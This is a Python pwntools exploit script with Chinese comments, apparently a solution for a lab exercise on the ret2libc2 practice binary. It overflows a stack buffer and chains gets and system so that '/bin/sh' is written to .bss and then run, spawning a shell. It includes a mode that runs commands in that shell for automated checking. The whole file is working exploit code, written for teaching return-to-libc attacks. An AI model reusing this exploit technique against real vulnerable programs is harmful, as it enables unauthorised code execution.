#!/usr/bin/env python3
# 实验 2A - ret2libc2, 方案 (2): 连续两次劫持, 不需要 pop 指令
#
# 同样是先用 gets 把 "/bin/sh" 写进可写内存, 再调用 system, 但不靠 pop ebx; ret 来对齐栈,
# 而是利用 gets 的返回地址: 依次在栈上放好
#     [gets] [system] [buf2] [buf2]
#     ret -> gets(buf2)   读入 "/bin/sh"
#          -> system(buf2)   gets 的返回地址就是 system, system 的参数就是栈上的下一个 buf2
#
# 用法: python3 exp2.py           拿到交互式 shell
#       python3 exp2.py id        非交互: 在拿到的 shell 里执行命令后退出 (./run.sh all 用它做自动验证)
import sys
from pwn import *

context(os='linux', arch='i386')

elf = ELF('./ret2libc2')

gets_addr = elf.plt['gets']
system_addr = elf.plt['system']
buf2_addr = elf.bss(0x20)                    # 任意可写地址即可, 取 .bss 里避开开头 stdin/stdout 指针的地方
log.info('gets@plt = %#x, system@plt = %#x, buf2 = %#x', gets_addr, system_addr, buf2_addr)

# 从 s 首地址到 main() 返回地址的距离 = ebp - s + 4, 由 tools/find_offset.py 量得
offset = 0x6c + 4

payload = flat([offset * b'A', \
                gets_addr, \
                system_addr, \
                buf2_addr, \
                buf2_addr])

sh = process('./ret2libc2')
sh.sendline(payload)
sh.sendline(b'/bin/sh')                      # 被 gets(buf2) 读走

if len(sys.argv) > 1:                       # 非交互: 拿到 shell 后执行给定命令, 供 ./run.sh all 自动验证
    try:
        sh.recvrepeat(0.3)                   # 先等目标程序把第一行读走, 否则命令会被它提前读进自己的 stdio 缓冲区
        sh.sendline(' '.join(sys.argv[1:]).encode())
        print(sh.recvrepeat(1).decode(errors='replace'), end='')
    except (EOFError, OSError):             # 进程已经崩溃, 说明没有拿到 shell
        sys.exit('[!] exploit failed: process died')
    sh.close()
else:
    sh.interactive()
